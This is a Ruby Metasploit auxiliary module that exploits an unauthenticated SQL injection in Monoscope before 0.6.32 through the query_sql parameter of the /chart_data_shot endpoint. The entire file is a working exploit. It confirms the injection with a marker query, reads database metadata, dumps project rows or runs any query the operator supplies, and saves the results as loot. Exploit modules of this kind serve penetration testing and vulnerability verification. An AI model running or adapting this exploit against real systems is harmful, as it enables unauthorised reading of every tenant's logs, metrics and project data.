# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'json'

class MetasploitModule < Msf::Auxiliary
  include Msf::Auxiliary::Report
  include Msf::Exploit::Remote::HttpClient
  prepend Msf::Exploit::Remote::AutoCheck

  DEFAULT_PID = '00000000-0000-0000-0000-000000000000'

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Monoscope Unauthenticated SQL Injection',
        'Description' => %q{
          Monoscope before 0.6.32 exposes an unauthenticated `GET /chart_data_shot`
          endpoint that passes the caller-supplied `query_sql` parameter directly
          to an unparameterised database query without project or tenant scoping.
          An unauthenticated attacker can execute arbitrary SQL and read logs,
          spans, metrics, and project rows belonging to every tenant.

          This module confirms the injection using a random marker query, reads
          database metadata, and retrieves rows from `projects.projects`.
          Monoscope 0.6.32 removes the unauthenticated route.
        },
        'Author' => [
          'Keller-EC'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-154827'],
          ['GHSA', 'cfm9-8f3r-vfmj', 'monoscope-tech/monoscope'],
          ['URL', 'https://www.vulncheck.com/advisories/monoscope-before-0.6.32-sql-injection-via-chart-data-shot-query-sql-parameter'],
          ['URL', 'https://github.com/monoscope-tech/monoscope/commit/ec85b3987040dddfac8d48bed1dcbc630e4dc299'],
          ['URL', 'https://github.com/monoscope-tech/monoscope/commit/fff5b429d4019f886125c3f21fb2cf098cbfa2a1']
        ],
        'DisclosureDate' => '2026-12-17',
        'DefaultOptions' => {
          'RPORT' => 8080
        },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options([
      OptString.new('TARGETURI', [true, 'Base path to Monoscope', '/']),
      OptString.new('PID', [false, 'Project UUID passed as the pid parameter', DEFAULT_PID]),
      OptString.new('SQL_QUERY', [false, 'Optional SELECT query to execute instead of the default projects query', '']),
      OptInt.new('MAX_ROWS', [true, 'Maximum rows to request from the default projects query', 100])
    ])
  end

  def check
    marker = "monoscope_#{Rex::Text.rand_text_alphanumeric(12)}"
    rows = execute_query("SELECT '#{marker}' AS marker")
    return Exploit::CheckCode::Safe('Target does not expose an injectable /chart_data_shot endpoint') unless rows

    unless rows.flatten.any? { |value| value.to_s.include?(marker) }
      return Exploit::CheckCode::Safe('SQL query executed but the random marker was not returned')
    end

    Exploit::CheckCode::Vulnerable('Unauthenticated SQL injection confirmed via the /chart_data_shot query_sql parameter')
  rescue Rex::ConnectionError => e
    Exploit::CheckCode::Unknown("Connection failed: #{e.message}")
  end

  def run
    print_status('Confirming unauthenticated SQL injection')
    marker = "monoscope_#{Rex::Text.rand_text_alphanumeric(12)}"
    rows = execute_query("SELECT '#{marker}' AS marker")
    unless rows && rows.flatten.any? { |value| value.to_s.include?(marker) }
      fail_with(Failure::NoAccess, 'Target does not appear vulnerable to CVE-2026-154827')
    end

    print_good('Unauthenticated SQL injection confirmed (marker query succeeded)')

    info = gather_database_info
    fail_with(Failure::UnexpectedReply, 'Could not read database metadata through the injection') unless info

    print_good("Database: #{info[:database]} (user: #{info[:db_user]})")
    print_good("Version: #{info[:version]}")

    custom_sql = datastore['SQL_QUERY'].to_s.strip
    if custom_sql.empty?
      limit = [datastore['MAX_ROWS'].to_i, 1].max
      query = "SELECT id, title, description FROM projects.projects ORDER BY title LIMIT #{limit}"
    else
      query = custom_sql
    end

    print_status("Executing SQL query: #{query}")
    data_rows = execute_query(query)
    fail_with(Failure::UnexpectedReply, 'SQL query did not return data') if data_rows.nil?

    print_good("Query returned #{data_rows.length} row(s)")
    if custom_sql.empty?
      print_query_table(data_rows)
    else
      print_line(JSON.pretty_generate(data_rows))
    end

    loot_data = {
      'marker' => marker,
      'database' => info[:database],
      'db_user' => info[:db_user],
      'version' => info[:version],
      'sql' => query,
      'rows' => data_rows
    }
    loot_path = store_loot(
      'monoscope.sqli',
      'application/json',
      rhost,
      JSON.pretty_generate(loot_data),
      'monoscope_sqli.json',
      'Monoscope unauthenticated SQL injection output'
    )
    print_good("Saved output to #{loot_path}")
    report_service(host: rhost, port: rport, proto: 'tcp', name: ssl ? 'https' : 'http')
    report_vuln(host: rhost, port: rport, proto: 'tcp', name: fullname, refs: references, info: description.strip)
  rescue Rex::ConnectionError => e
    fail_with(Failure::Unreachable, e.message)
  end

  private

  def execute_query(sql)
    res = send_request_cgi({
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'chart_data_shot'),
      'vars_get' => {
        'pid' => datastore['PID'],
        'data_type' => 'text',
        'query_sql' => sql
      }
    })
    return nil unless res && res.code == 200

    payload = JSON.parse(res.body.to_s)
    return nil unless payload.is_a?(Hash)
    return nil if payload['error']

    rows = payload['data_text']
    rows.is_a?(Array) ? rows : nil
  rescue JSON::ParserError
    nil
  end

  def gather_database_info
    rows = execute_query('SELECT current_database() AS database, current_user AS db_user, version() AS version')
    return nil unless rows && rows.first && rows.first.length >= 3

    {
      database: rows.first[0].to_s,
      db_user: rows.first[1].to_s,
      version: rows.first[2].to_s
    }
  end

  def print_query_table(rows)
    table = Rex::Text::Table.new(
      'Header' => 'Monoscope projects',
      'Indent' => 1,
      'Columns' => %w[id title description]
    )
    rows.each do |row|
      values = row.is_a?(Array) ? row[0, 3] : [row]
      values += [''] * (3 - values.length) if values.length < 3
      table << values
    end
    print_line(table.to_s)
  end
end
